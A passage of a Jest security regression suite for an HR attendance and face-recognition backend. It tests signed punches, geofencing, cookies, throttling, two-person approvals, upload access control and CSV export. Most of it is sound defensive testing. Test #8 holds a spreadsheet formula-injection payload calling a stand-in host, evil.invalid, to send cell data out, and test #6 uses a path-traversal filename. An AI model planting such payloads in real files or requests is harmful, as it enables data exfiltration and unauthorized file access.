      const chFace = await service.issuePunchChallenge(user, 'dev-A');
      const tsFace = Date.now();
      const sigFace = crypto
        .sign(
          'sha256',
          Buffer.from(
            AttendanceService.buildPunchSignaturePayload({
              nonce: chFace.nonce,
              eventType: AttendanceEventType.CHECK_IN,
              latitude: office.latitude,
              longitude: office.longitude,
              timestamp: tsFace,
              selfieSha256: selfieHash,
            }),
            'utf8',
          ),
          devA.privateKey,
        )
        .toString('base64');

      await expect(
        service.recordAttendanceEvent(
          {
            eventType: AttendanceEventType.CHECK_IN,
            latitude: office.latitude,
            longitude: office.longitude,
            accuracyMeters: 10,
            isMocked: false,
            punchNonce: chFace.nonce,
            timestamp: tsFace,
            deviceId: 'dev-A',
            deviceSignature: sigFace,
            photoUrl: validSelfie,
          },
          user,
        ),
      ).rejects.toThrow(/Selfie face verification failed/i);

      // 6) Matching face with NO prior liveLocation is REJECTED (400) by default (does not record VALID/PRESENT)
      (faceMock.extractFaceDescriptor as jest.Mock).mockResolvedValueOnce({
        descriptor: enrolledDesc,
        detectionScore: 0.99,
      });
      const chCold = await service.issuePunchChallenge(user, 'dev-A');
      const tsCold = Date.now();
      const sigCold = crypto
        .sign(
          'sha256',
          Buffer.from(
            AttendanceService.buildPunchSignaturePayload({
              nonce: chCold.nonce,
              eventType: AttendanceEventType.CHECK_IN,
              latitude: office.latitude,
              longitude: office.longitude,
              timestamp: tsCold,
              selfieSha256: selfieHash,
            }),
            'utf8',
          ),
          devA.privateKey,
        )
        .toString('base64');

      await expect(
        service.recordAttendanceEvent(
          {
            eventType: AttendanceEventType.CHECK_IN,
            latitude: office.latitude,
            longitude: office.longitude,
            accuracyMeters: 10,
            isMocked: false,
            punchNonce: chCold.nonce,
            timestamp: tsCold,
            deviceId: 'dev-A',
            deviceSignature: sigCold,
            photoUrl: validSelfie,
          },
          user,
        ),
      ).rejects.toThrow(/Uncorroborated office location/i);
      expect(prismaMock.auditLog.create).toHaveBeenCalledWith(
        expect.objectContaining({
          data: expect.objectContaining({
            action: 'ATTENDANCE_PUNCH_REJECTED_UNCORROBORATED',
          }),
        }),
      );

      // 7) With corroborating liveLocation, an unenrolled employee face is held as SUSPICIOUS (ABSENT) until HR approves
      prismaMock.liveLocation.findUnique.mockResolvedValueOnce({
        latitude: office.latitude,
        longitude: office.longitude,
        updatedAt: new Date(Date.now() - 60 * 1000),
      });
      prismaMock.employee.findUnique.mockResolvedValueOnce({
        id: 'emp-1',
        companyId: 'comp-1',
        firstName: 'Test',
        lastName: 'User',
        employeeCode: 'T001',
        workLocationType: 'ON_SITE',
        employmentType: 'OFFICE',
        faceDescriptor: null,
        officeLocation: office,
        shift: { startTime: '09:00', endTime: '17:30', gracePeriodMinutes: 30 },
      });
      (faceMock.extractFaceDescriptor as jest.Mock).mockResolvedValueOnce({
        descriptor: enrolledDesc,
        detectionScore: 0.99,
      });
      const chUnenrolled = await service.issuePunchChallenge(user, 'dev-A');
      const tsUnenrolled = Date.now();
      const sigUnenrolled = crypto
        .sign(
          'sha256',
          Buffer.from(
            AttendanceService.buildPunchSignaturePayload({
              nonce: chUnenrolled.nonce,
              eventType: AttendanceEventType.CHECK_IN,
              latitude: office.latitude,
              longitude: office.longitude,
              timestamp: tsUnenrolled,
              selfieSha256: selfieHash,
            }),
            'utf8',
          ),
          devA.privateKey,
        )
        .toString('base64');

      const heldRes: any = await service.recordAttendanceEvent(
        {
          eventType: AttendanceEventType.CHECK_IN,
          latitude: office.latitude,
          longitude: office.longitude,
          accuracyMeters: 10,
          isMocked: false,
          punchNonce: chUnenrolled.nonce,
          timestamp: tsUnenrolled,
          deviceId: 'dev-A',
          deviceSignature: sigUnenrolled,
          photoUrl: validSelfie,
        },
        user,
      );

      expect(heldRes.heldForReview).toBe(true);
      expect(heldRes.validationStatus).toBe(GeofenceValidationStatus.SUSPICIOUS);
      expect(heldRes.status).toBe(AttendanceStatus.ABSENT);
      expect(heldRes.reviewReasons).toContain('[FaceNotEnrolled]');

      // 8) HR approves flagged punch -> promotes event to VALID and AttendanceRecord to PRESENT
      prismaMock.attendanceEvent.findUnique.mockResolvedValueOnce({
        id: 'evt-held-1',
        eventType: AttendanceEventType.CHECK_IN,
        timestamp: new Date(tsUnenrolled),
        isWithinGeofence: true,
        distanceMeters: 0,
        attendanceRecord: { id: 'att-1', firstCheckIn: null, isLate: false, lateMinutes: 0 },
        employee: {
          id: 'emp-1',
          companyId: 'comp-1',
          workLocationType: 'ON_SITE',
          employmentType: 'OFFICE',
          shift: { startTime: '09:00', endTime: '17:30', gracePeriodMinutes: 30 },
          officeLocation: office,
        },
        officeLocation: office,
      });
      await service.reviewFlaggedEvent(
        'evt-held-1',
        { decision: 'APPROVE', reviewRemarks: 'Confirmed via CCTV' },
        { ...user, roles: ['HR_ADMIN'] },
      );
      expect(prismaMock.attendanceRecord.update).toHaveBeenCalledWith(
        expect.objectContaining({
          where: { id: 'att-1' },
          data: expect.objectContaining({ status: AttendanceStatus.PRESENT }),
        }),
      );

      // 9) When REQUIRE_PLAY_INTEGRITY is unset (default ON), attendance/event without integrityToken is rejected
      delete process.env.REQUIRE_PLAY_INTEGRITY;
      prismaMock.liveLocation.findUnique.mockResolvedValueOnce({
        latitude: office.latitude,
        longitude: office.longitude,
        updatedAt: new Date(Date.now() - 60 * 1000),
      });
      const chAttest = await service.issuePunchChallenge(user, 'dev-A');
      const tsAttest = Date.now();
      const sigAttest = crypto
        .sign(
          'sha256',
          Buffer.from(
            AttendanceService.buildPunchSignaturePayload({
              nonce: chAttest.nonce,
              eventType: AttendanceEventType.CHECK_IN,
              latitude: office.latitude,
              longitude: office.longitude,
              timestamp: tsAttest,
              selfieSha256: selfieHash,
            }),
            'utf8',
          ),
          devA.privateKey,
        )
        .toString('base64');

      await expect(
        service.recordAttendanceEvent(
          {
            eventType: AttendanceEventType.CHECK_IN,
            latitude: office.latitude,
            longitude: office.longitude,
            accuracyMeters: 10,
            isMocked: false,
            punchNonce: chAttest.nonce,
            timestamp: tsAttest,
            deviceId: 'dev-A',
            deviceSignature: sigAttest,
            photoUrl: validSelfie,
          },
          user,
        ),
      ).rejects.toThrow(/Google Play Integrity token is required/i);
    } finally {
      writeSpy.mockRestore();
    }
  });

  // #A3 httpOnly auth cookies on Web login/logout & cookie JWT extraction
  it('#A3 sets httpOnly auth cookies on login, clears on logout, and extracts JWT from cookie', async () => {
    const authServiceMock = {
      login: jest.fn().mockResolvedValue({
        user: { id: 'u1', email: 'u1@co.com' },
        tokens: { accessToken: 'access-jwt', refreshToken: 'refresh-jwt', expiresIn: '15m' },
      }),
      logout: jest.fn().mockResolvedValue({ message: 'Logged out successfully' }),
    } as any;

    const controller = new AuthController(authServiceMock);
    const cookieCalls: Array<{ name: string; value: string; opts: any }> = [];
    const clearedCookies: Array<{ name: string; opts: any }> = [];
    const resMock: any = {
      cookie: jest.fn((name, value, opts) => cookieCalls.push({ name, value, opts })),
      clearCookie: jest.fn((name, opts) => clearedCookies.push({ name, opts })),
    };

    await controller.login(
      { identifier: 'u1@co.com', password: 'Password123!' },
      { ip: '127.0.0.1' } as any,
      resMock,
    );

    expect(cookieCalls).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          name: 'hrms_access_token',
          value: 'access-jwt',
          opts: expect.objectContaining({ httpOnly: true, sameSite: 'lax', path: '/' }),
        }),
        expect.objectContaining({
          name: 'hrms_refresh_token',
          value: 'refresh-jwt',
          opts: expect.objectContaining({ httpOnly: true, sameSite: 'lax', path: '/' }),
        }),
      ]),
    );

    await controller.logout(
      { id: 'u1' } as any,
      { headers: { cookie: 'hrms_refresh_token=refresh-jwt' } } as any,
      resMock,
    );
    expect(authServiceMock.logout).toHaveBeenCalledWith({ id: 'u1' }, 'refresh-jwt');
    expect(clearedCookies.map((c) => c.name)).toEqual(
      expect.arrayContaining(['hrms_access_token', 'hrms_refresh_token']),
    );

    const strategy = new JwtStrategy(
      { getOrThrow: jest.fn(() => 'test-jwt-secret-that-is-long-enough') } as any,
      {} as any,
    );
    const extractor = (strategy as any)._jwtFromRequest;
    expect(extractor({ headers: { cookie: 'foo=bar; hrms_access_token=cookie.jwt.token' } })).toBe(
      'cookie.jwt.token',
    );
  });

  // #A4 Deactivated/suspended accounts return identical error message to unknown/bad password
  it('#A4 returns identical UnauthorizedException for deactivated account and unknown user', async () => {
    const userFindFirst = jest.fn();
    const service = new AuthService(
      { user: { findFirst: userFindFirst } } as any,
      {} as any,
      {} as any,
    );

    userFindFirst.mockResolvedValueOnce(null);
    let unknownErr = '';
    try {
      await service.login({ identifier: 'nobody@co.com', password: 'AnyPassword1!' }, '10.0.0.10');
    } catch (e: any) {
      unknownErr = e.message;
    }

    const validHash = await require('bcrypt').hash('CorrectPass123!', 4);
    userFindFirst.mockResolvedValueOnce({ id: 'u-inactive', passwordHash: validHash, status: 'INACTIVE' });
    let inactiveErr = '';
    try {
      await service.login({ identifier: 'inactive@co.com', password: 'CorrectPass123!' }, '10.0.0.11');
    } catch (e: any) {
      inactiveErr = e.message;
    }

    expect(inactiveErr).toBe(unknownErr);
  });

  // #2 Global ThrottlerGuard + strict per-route limits + FaceRecognitionService concurrency cap
  it('#2 registers global ThrottlerGuard, strict attendance throttles, and caps concurrent face jobs', async () => {
    const providers = Reflect.getMetadata('providers', AppModule) || [];
    const globalGuards = providers
      .filter((p: any) => p && typeof p === 'object' && p.provide === APP_GUARD)
      .map((p: any) => p.useClass);
    expect(globalGuards).toContain(ThrottlerGuard);

    // Per-route strict throttle metadata on attendance/event, attendance/challenge, employees/:id/face
    const challengeLimit = Reflect.getMetadata(
      'THROTTLER:LIMITdefault',
      AttendanceController.prototype.getPunchChallenge,
    );
    const eventLimit = Reflect.getMetadata(
      'THROTTLER:LIMITdefault',
      AttendanceController.prototype.recordEvent,
    );
    const faceEnrollLimit = Reflect.getMetadata(
      'THROTTLER:LIMITdefault',
      EmployeesController.prototype.enrollEmployeeFace,
    );
    expect(challengeLimit).toBeLessThanOrEqual(15);
    expect(eventLimit).toBeLessThanOrEqual(10);
    expect(faceEnrollLimit).toBeLessThanOrEqual(10);

    // Concurrency cap in FaceRecognitionService rejects queue overflow with 503
    process.env.FACE_MAX_CONCURRENT_JOBS = '1';
    process.env.FACE_MAX_QUEUED_JOBS = '1';
    const faceSvc = new FaceRecognitionService();
    let releaseFirst!: () => void;
    const firstGate = new Promise<void>((res) => {
      releaseFirst = res;
    });
    const runCap = (faceSvc as any).runWithConcurrencyCap.bind(faceSvc);

    const job1 = runCap(async () => {
      await firstGate;
      return 'ok1';
    });
    const job2 = runCap(async () => 'ok2');
    await expect(runCap(async () => 'overflow')).rejects.toThrow(ServiceUnavailableException);

    releaseFirst();
    await expect(Promise.all([job1, job2])).resolves.toEqual(['ok1', 'ok2']);
  });

  // #3 Two-person approval for ON_SITE -> FIELD reclassification and recent-reclassification punch review
  it('#3 requires second approver for ON_SITE -> FIELD switch and flags recent out-of-geofence punches', async () => {
    const empRow: any = {
      id: 'emp-1',
      userId: 'u-emp-1',
      companyId: 'comp-1',
      employeeCode: 'EMP001',
      workLocationType: 'ON_SITE',
      employmentType: 'OFFICE',
      pendingWorkLocationType: null,
      pendingEmploymentType: null,
      reclassificationRequestedBy: null,
      reclassificationRequestedAt: null,
    };

    const prismaMock: any = {
      employee: {
        findUnique: jest.fn(async ({ where }: any) => (where?.id === 'emp-1' ? { ...empRow } : null)),
        update: jest.fn(async ({ data }: any) => {
          Object.assign(empRow, data);
          return { ...empRow };
        }),
      },
      auditLog: { create: jest.fn().mockResolvedValue({ id: 'aud-1' }) },
      $transaction: jest.fn(async (cb: any) => cb(prismaMock)),
    };

    const empService = new EmployeesService(prismaMock);
    const hr1: any = { id: 'hr-1', email: 'hr1@co.com', companyId: 'comp-1', isSuperAdmin: false, roles: ['HR_MANAGER'] };
    const hr2: any = { id: 'hr-2', email: 'hr2@co.com', companyId: 'comp-1', isSuperAdmin: false, roles: ['HR_ADMIN'] };

    // 1) HR1 switching ON_SITE -> FIELD queues pending reclassification (does NOT remove geofence yet)
    const updateRes: any = await empService.update(
      'emp-1',
      { employmentType: 'FIELD' as any },
      hr1,
    );
    expect(updateRes.reclassificationPending).toBe(true);
    expect(empRow.workLocationType).toBe('ON_SITE');
    expect(empRow.employmentType).toBe('OFFICE');
    expect(empRow.pendingEmploymentType).toBe('FIELD');

    // 2) Same HR1 cannot self-approve
    await expect(
      empService.reviewFieldReclassification('emp-1', 'APPROVE', hr1),
    ).rejects.toThrow(ForbiddenException);

    // 3) Different HR2 approves -> now employee becomes FIELD / OFF_SITE with reclassificationApprovedAt set
    const approved = await empService.reviewFieldReclassification('emp-1', 'APPROVE', hr2);
    expect(approved.employmentType).toBe('FIELD');
    expect(approved.workLocationType).toBe('OFF_SITE');
    expect(approved.reclassificationApprovedAt).toBeInstanceOf(Date);

    // 4) Out-of-geofence punch immediately after reclassification is held as SUSPICIOUS ([RecentFieldReclassification])
    process.env.REQUIRE_PLAY_INTEGRITY = 'false';
    const office = { id: 'off-1', name: 'HQ', latitude: 17.7, longitude: 83.3, radiusMeters: 50 };
    const { publicKey, privateKey } = crypto.generateKeyPairSync('ec', { namedCurve: 'prime256v1' });
    const publicKeyPem = publicKey.export({ type: 'spki', format: 'pem' }).toString();
    const validPng = Buffer.alloc(2500, 0);
    Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d, 0x49, 0x48, 0x44, 0x52]).copy(validPng, 0);
    validPng.writeUInt32BE(160, 16);
    validPng.writeUInt32BE(160, 20);
    const validSelfie = `data:image/png;base64,${validPng.toString('base64')}`;
    const selfieHash = crypto.createHash('sha256').update(validPng).digest('hex');

    const enrolledDesc = new Array(128).fill(0.1);
    const realFaceSvc = new FaceRecognitionService();
    const faceMock = {
      extractFaceDescriptor: jest.fn().mockResolvedValue({ descriptor: enrolledDesc, detectionScore: 0.99 }),
      parseStoredDescriptor: jest.fn((raw: unknown) => realFaceSvc.parseStoredDescriptor(raw)),
      compareDescriptors: jest.fn((a: number[], b: number[]) => realFaceSvc.compareDescriptors(a, b)),
    } as unknown as FaceRecognitionService;

    const attPrisma: any = {
      employee: {
        findUnique: jest.fn().mockResolvedValue({
          ...empRow,
          faceDescriptor: enrolledDesc,
          officeLocation: office,
          shift: { startTime: '09:00', endTime: '17:30', gracePeriodMinutes: 30 },
        }),
      },
      trustedDevice: {
        findFirst: jest.fn().mockResolvedValue({ id: 'td-1', userId: 'u-emp-1', deviceId: 'dev-1', publicKeyPem, isActive: true }),
        update: jest.fn().mockResolvedValue({ id: 'td-1' }),
      },
      officeLocation: { findMany: jest.fn().mockResolvedValue([office]) },
      liveLocation: { findUnique: jest.fn().mockResolvedValue(null), upsert: jest.fn() },
      attendanceEvent: { findFirst: jest.fn().mockResolvedValue(null), create: jest.fn().mockResolvedValue({ id: 'evt-1' }) },
      attendanceRecord: {
        findFirst: jest.fn().mockResolvedValue(null),
        create: jest.fn().mockResolvedValue({ id: 'att-1', status: AttendanceStatus.ABSENT, firstCheckIn: null }),
        update: jest.fn().mockResolvedValue({ id: 'att-1' }),
      },
    };
    const attService = new AttendanceService(attPrisma, undefined, faceMock);
    const empUser: any = {
      id: 'u-emp-1',
      email: 'e@co.com',
      companyId: 'comp-1',
      employeeId: 'emp-1',
      roles: ['EMPLOYEE'],
      permissions: [],
      sessionId: 's-1',
    };

    const writeSpy = jest.spyOn(fs.promises, 'writeFile').mockResolvedValue(undefined);
    try {
      const ch = await attService.issuePunchChallenge(empUser, 'dev-1');
      const ts = Date.now();
      const sig = crypto
        .sign(
          'sha256',
          Buffer.from(
            AttendanceService.buildPunchSignaturePayload({
              nonce: ch.nonce,
              eventType: AttendanceEventType.CHECK_IN,
              latitude: 18.2,
              longitude: 83.4,
              timestamp: ts,
              selfieSha256: selfieHash,
            }),
            'utf8',
          ),
          privateKey,
        )
        .toString('base64');

      const res: any = await attService.recordAttendanceEvent(
        {
          eventType: AttendanceEventType.CHECK_IN,
          latitude: 18.2,
          longitude: 83.4,
          accuracyMeters: 10,
          isMocked: false,
          punchNonce: ch.nonce,
          timestamp: ts,
          deviceId: 'dev-1',
          deviceSignature: sig,
          photoUrl: validSelfie,
        },
        empUser,
      );
      expect(res.heldForReview).toBe(true);
      expect(res.validationStatus).toBe(GeofenceValidationStatus.SUSPICIOUS);
      expect(res.status).toBe(AttendanceStatus.ABSENT);
      expect(res.reviewReasons).toContain('[RecentFieldReclassification]');
    } finally {
      writeSpy.mockRestore();
    }
  });

  // #3b Tracking toggleWorkLocation cannot bypass two-person ON_SITE -> OFF_SITE (FIELD) approval
  it('#3b TrackingService.toggleWorkLocation stages ON_SITE -> OFF_SITE for second approver and rejects cross-company bulk updates', async () => {
    const empRow: any = {
      id: 'emp-1',
      userId: 'u-emp-1',
      companyId: 'comp-1',
      employeeCode: 'EMP001',
      workLocationType: 'ON_SITE',
      employmentType: 'OFFICE',
    };
    const prismaMock: any = {
      employee: {
        findUnique: jest.fn(async ({ where }: any) => (where?.id === 'emp-1' ? { ...empRow } : null)),
        findFirst: jest.fn(async ({ where }: any) =>
          where?.companyId === 'comp-2'
            ? { id: 'emp-other', companyId: 'comp-2', employeeCode: 'GT001', email: 'a@comp2.com' }
            : null,
        ),
        update: jest.fn(async ({ data }: any) => Object.assign(empRow, data)),
      },
      user: {
        findUnique: jest.fn(async () => ({ id: 'u-other', email: 'a@comp2.com' })),
      },
      auditLog: { create: jest.fn().mockResolvedValue({ id: 'aud-1' }) },
      $transaction: jest.fn(async (cb: any) => cb(prismaMock)),
    };

    const trackingService = new TrackingService(prismaMock);
    const hr1: any = { id: 'hr-1', email: 'hr1@co.com', companyId: 'comp-1', isSuperAdmin: false, roles: ['HR_MANAGER'] };
    const toggleRes: any = await trackingService.toggleWorkLocation('emp-1', { workLocationType: 'OFF_SITE' as any }, hr1);
    expect(toggleRes.reclassificationPending).toBe(true);
    expect(empRow.workLocationType).toBe('ON_SITE');
    expect(empRow.employmentType).toBe('OFFICE');

    // bulkCreate scopes existing employee lookup by caller's companyId (cannot leak or update comp-2)
    const empService = new EmployeesService(prismaMock);
    const bulkRes = await empService.bulkCreate(
      [{ employeeCode: 'GT001', email: 'a@comp2.com', firstName: 'Hack', lastName: 'User' } as any],
      hr1,
    );
    expect(prismaMock.employee.findFirst).toHaveBeenCalledWith(
      expect.objectContaining({
        where: expect.objectContaining({ companyId: 'comp-1' }),
      }),
    );
    expect(bulkRes.failedCount).toBe(1);
    expect(bulkRes.updatedCount).toBe(0);
    expect(bulkRes.errors[0].error).toContain('cannot be used');
  });

  // #4 TrackingController.receiveFieldPing rejects forged employeeId telemetry injection
  it('#4 TrackingController.receiveFieldPing binds employeeId to caller and rejects forged employeeId', async () => {
    const trackingServiceMock: any = {
      updateLiveLocation: jest.fn().mockResolvedValue({ data: { employeeId: 'emp-1' }, meta: {} }),
      getGateway: jest.fn().mockReturnValue(undefined),
    };
    const controller = new TrackingController(trackingServiceMock, undefined);
    const caller: any = { id: 'u-1', employeeId: 'emp-1', companyId: 'comp-1', roles: ['EMPLOYEE'] };

    await expect(
      controller.receiveFieldPing(
        { employeeId: 'emp-victim', latitude: 17.7, longitude: 83.3 },
        caller,
      ),
    ).rejects.toThrow(ForbiddenException);
    expect(trackingServiceMock.updateLiveLocation).not.toHaveBeenCalled();
  });

  // #5 One-time signed mobile self-enrollment (POST /employees/me/face), HR review & Auth profile descriptor stripping
  it('#5 enrollSelfFace requires signed nonce + bound device, stages PENDING for HR approval, and getProfile omits descriptor', async () => {
    process.env.REQUIRE_PLAY_INTEGRITY = 'false';
    const validPng = Buffer.alloc(2500, 0);
    Buffer.from([
      0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a,
      0x00, 0x00, 0x00, 0x0d, 0x49, 0x48, 0x44, 0x52,
    ]).copy(validPng, 0);
    validPng.writeUInt32BE(160, 16);
    validPng.writeUInt32BE(160, 20);
    const validPhotoB64 = `data:image/png;base64,${validPng.toString('base64')}`;
    const selfieSha256 = crypto.createHash('sha256').update(validPng).digest('hex');

    const { publicKey, privateKey } = crypto.generateKeyPairSync('ec', { namedCurve: 'prime256v1' });
    const publicKeyPem = publicKey.export({ type: 'spki', format: 'pem' }).toString();

    const empRow: any = {
      id: 'emp-self-1',
      userId: 'u-self-1',
      companyId: 'comp-1',
      facePhotoUrl: null,
      faceDescriptor: null,
      faceEnrolledAt: null,
      faceEnrollmentStatus: 'APPROVED',
    };

    const usedNonces = new Set<string>();
    const prismaMock: any = {
      employee: {
        findFirst: jest.fn(async () => ({ ...empRow })),
        findUnique: jest.fn(async () => ({ ...empRow })),
        updateMany: jest.fn(async ({ where, data }: any) => {
          if (where.faceEnrolledAt === null && empRow.faceEnrolledAt === null) {
            Object.assign(empRow, data);
            return { count: 1 };
          }
          return { count: 0 };
        }),
        update: jest.fn(async ({ data }: any) => {
          Object.assign(empRow, data);
          return { ...empRow };
        }),
      },
      punchChallenge: {
        findUnique: jest.fn(async ({ where }: any) =>
          where.nonce === 'nonce-self-1' && !usedNonces.has(where.nonce)
            ? {
                id: 'pc-1',
                nonce: 'nonce-self-1',
                userId: 'u-self-1',
                sessionId: null,
                deviceId: 'bound-dev-1',
                expiresAt: new Date(Date.now() + 60000),
                usedAt: null,
              }
            : null,
        ),
        updateMany: jest.fn(async ({ where }: any) => {
          if (where.id === 'pc-1' && !usedNonces.has('nonce-self-1')) {
            usedNonces.add('nonce-self-1');
            return { count: 1 };
          }
          return { count: 0 };
        }),
      },
      trustedDevice: {
        findFirst: jest.fn(async ({ where }: any) =>
          where.deviceId === 'bound-dev-1'
            ? { id: 'td-1', userId: 'u-self-1', deviceId: 'bound-dev-1', publicKeyPem, isActive: true }
            : null,
        ),
        update: jest.fn().mockResolvedValue({ id: 'td-1' }),
      },
      auditLog: { create: jest.fn().mockResolvedValue({ id: 'aud-1' }) },
      user: {
        findUnique: jest.fn(async () => ({
          id: 'u-self-1',
          email: 'emp@co.com',
          employee: { ...empRow },
          roles: [],
        })),
      },
    };

    const faceMock = {
      extractFaceDescriptor: jest.fn().mockResolvedValue({
        descriptor: new Array(128).fill(0.25),
        detectionScore: 0.99,
      }),
    } as unknown as FaceRecognitionService;

    const empService = new EmployeesService(prismaMock, faceMock);
    const caller: any = { id: 'u-self-1', email: 'emp@co.com', companyId: 'comp-1', roles: ['EMPLOYEE'] };
    const ts = Date.now();
    const sig = crypto
      .sign(
        'sha256',
        Buffer.from(
          buildSignedActionPayload({
            nonce: 'nonce-self-1',
            eventType: 'FACE_ENROLL',
            latitude: 0,
            longitude: 0,
            timestamp: ts,
            selfieSha256,
          }),
          'utf8',
        ),
        privateKey,
      )
      .toString('base64');

    // 1) Unsigned / missing nonce blocked
    await expect(
      empService.enrollSelfFace(caller, { base64: validPhotoB64, deviceId: 'bound-dev-1' }),
    ).rejects.toThrow(BadRequestException);

    // 2) Signed first-time enrollment from bound device succeeds and stages PENDING
    const writeSpy = jest.spyOn(fs.promises, 'writeFile').mockResolvedValue(undefined);
    const unlinkSpy = jest.spyOn(fs.promises, 'unlink').mockResolvedValue(undefined);
    try {
      const enrolled = await empService.enrollSelfFace(caller, {
        base64: validPhotoB64,
        deviceId: 'bound-dev-1',
        punchNonce: 'nonce-self-1',
        timestamp: ts,
        deviceSignature: sig,
      });
      expect(enrolled.faceEnrolled).toBe(true);
      expect(enrolled.faceEnrollmentStatus).toBe('PENDING');
      expect(enrolled.facePhotoUrl).toMatch(/^\/uploads\/faces\/face-enrolled-emp-self-1-/);
      expect(empRow.faceEnrolledAt).toBeInstanceOf(Date);
      expect(empRow.faceEnrollmentStatus).toBe('PENDING');

      // 3) Second attempt by employee is locked forever
      await expect(
        empService.enrollSelfFace(caller, {
          base64: validPhotoB64,
          deviceId: 'bound-dev-1',
          punchNonce: 'nonce-self-1',
          timestamp: ts,
          deviceSignature: sig,
        }),
      ).rejects.toThrow(ForbiddenException);

      // 4) HR reviews and approves face enrollment
      const hrUser: any = { id: 'hr-1', email: 'hr@co.com', companyId: 'comp-1', isSuperAdmin: false, roles: ['HR_ADMIN'] };
      const approveRes = await empService.reviewFaceEnrollment('emp-self-1', 'APPROVE', hrUser);
      expect(approveRes.faceEnrollmentStatus).toBe('APPROVED');
      expect(empRow.faceEnrollmentStatus).toBe('APPROVED');

      // HR can also reject -> clears photo so employee must re-enroll
      const rejectRes = await empService.reviewFaceEnrollment('emp-self-1', 'REJECT', hrUser);
      expect(rejectRes.faceEnrollmentStatus).toBe('REJECTED');
      expect(empRow.faceEnrolledAt).toBeNull();

      // HR direct enroll sets APPROVED
      const hrRes = await empService.enrollFace('emp-self-1', hrUser, { base64: validPhotoB64 });
      expect(hrRes.faceEnrolled).toBe(true);
      expect(hrRes.faceEnrollmentStatus).toBe('APPROVED');

      // 5) AuthService.getProfile strips faceDescriptor and sets faceEnrolled
      const authSvc = new AuthService(prismaMock, {} as any, {} as any);
      const profile: any = await authSvc.getProfile(caller);
      expect(profile.employee.faceDescriptor).toBeUndefined();
      expect(profile.employee.faceEnrolled).toBe(true);
      expect(profile.employee.facePhotoUrl).toBeTruthy();

      // 6) Throttle & route access metadata check for enrollMyFace
      const rolesMeta = Reflect.getMetadata(ROLES_KEY, EmployeesController.prototype.enrollMyFace);
      const throttleLimit = Reflect.getMetadata('THROTTLER:LIMITdefault', EmployeesController.prototype.enrollMyFace);
      expect(rolesMeta).toBeUndefined();
      expect(throttleLimit).toBeLessThanOrEqual(10);
    } finally {
      writeSpy.mockRestore();
      unlinkSpy.mockRestore();
    }
  });

  // #6 Protected uploads route enforces authentication, path safety, and tenant/owner authorization
  it('#6 UploadsController denies cross-company and unauthorized access to faces/attendance media', async () => {
    const prismaMock: any = {
      employee: {
        findFirst: jest.fn().mockResolvedValue({
          id: 'emp-1',
          userId: 'u-emp-1',
          companyId: 'comp-1',
        }),
      },
      attendanceEvent: { findFirst: jest.fn().mockResolvedValue(null) },
    };
    const ctrl = new UploadsController(prismaMock);
    const resMock: any = { setHeader: jest.fn(), sendFile: jest.fn() };

    await expect(
      ctrl.getProtectedMedia('faces', '..\\secret.txt', { id: 'u-emp-1', companyId: 'comp-1', roles: ['EMPLOYEE'] } as any, resMock),
    ).rejects.toThrow();

    await expect(
      ctrl.getProtectedMedia(
        'faces',
        'face-enrolled-emp-1-123.jpg',
        { id: 'hr-other', companyId: 'comp-2', isSuperAdmin: false, roles: ['HR_ADMIN'] } as any,
        resMock,
      ),
    ).rejects.toThrow(ForbiddenException);

    await expect(
      ctrl.getProtectedMedia(
        'faces',
        'face-enrolled-emp-1-123.jpg',
        { id: 'u-other-emp', companyId: 'comp-1', isSuperAdmin: false, roles: ['EMPLOYEE'] } as any,
        resMock,
      ),
    ).rejects.toThrow(ForbiddenException);
  });

  // #7 Concurrent approval race prevention on LeaveService and AttendanceService
  it('#7 reviewLeave and reviewCorrection reject concurrent double-approvals with ConflictException', async () => {
    const leavePrisma: any = {
      leaveApplication: {
        findUnique: jest.fn().mockResolvedValue({
          id: 'la-1',
          companyId: 'comp-1',
          employeeId: 'emp-1',
          leaveTypeId: 'lt-1',
          status: 'PENDING',
          startDate: new Date('2026-12-23T00:00:00Z'),
          endDate: new Date('2026-12-23T00:00:00Z'),
          totalDays: 1,
          employee: { id: 'emp-1', userId: 'u-1', firstName: 'A', lastName: 'B' },
          leaveType: { name: 'CL' },
        }),
        updateMany: jest.fn().mockResolvedValue({ count: 0 }),
      },
      $transaction: jest.fn(async (cb: any) => cb(leavePrisma)),
    };
    const leaveSvc = new LeaveService(leavePrisma);
    await expect(
      leaveSvc.reviewLeave(
        'la-1',
        { status: 'APPROVED' as any },
        { id: 'hr-1', companyId: 'comp-1', isSuperAdmin: false, roles: ['HR_ADMIN'] } as any,
      ),
    ).rejects.toThrow(ConflictException);

    const attPrisma: any = {
      attendanceCorrectionRequest: {
        findUnique: jest.fn().mockResolvedValue({
          id: 'cor-1',
          companyId: 'comp-1',
          employeeId: 'emp-1',
          status: 'PENDING',
          requestDate: new Date('2026-12-23T00:00:00Z'),
        }),
        updateMany: jest.fn().mockResolvedValue({ count: 0 }),
      },
      $transaction: jest.fn(async (cb: any) => cb(attPrisma)),
    };
    const attSvc = new AttendanceService(attPrisma);
    await expect(
      attSvc.reviewCorrection(
        'cor-1',
        { status: 'APPROVED' as any },
        { id: 'hr-1', companyId: 'comp-1', isSuperAdmin: false, roles: ['HR_ADMIN'] } as any,
      ),
    ).rejects.toThrow(ConflictException);
  });

  // #8 CSV formula injection neutralization and production exception message redaction
  it('#8 exportAttendanceCsv neutralizes spreadsheet formulas and AllExceptionsFilter redacts internal errors in production', async () => {
    const reportsPrisma: any = {
      attendanceRecord: {
        findMany: jest.fn().mockResolvedValue([
          {
            employee: { employeeCode: 'E01', firstName: 'Alice', lastName: 'A "Quote"', department: { name: 'Ops' } },
            date: new Date('2026-12-22T00:00:00Z'),
            status: 'PRESENT',
            firstCheckIn: null,
            lastCheckOut: null,
            isLate: false,
            lateMinutes: 0,
            totalWorkMinutes: 480,
            remarks: '=HYPERLINK("http://evil.invalid/?x="&A1,"click")',
          },
        ]),
      },
    };
    const reportsSvc = new ReportsService(reportsPrisma);
    const csv = await reportsSvc.exportAttendanceCsv(
      { id: 'hr-1', companyId: 'comp-1', isSuperAdmin: false, roles: ['HR_ADMIN'] } as any,
      { date: '2026-12-22', companyId: 'comp-1' },
    );
    expect(csv).toContain('"\'=HYPERLINK(""http://evil.invalid/?x=""&A1,""click"")"');
    expect(csv).toContain('"Alice A ""Quote"""');

    process.env.NODE_ENV = 'production';
    const filter = new AllExceptionsFilter();
    const jsonMock = jest.fn();
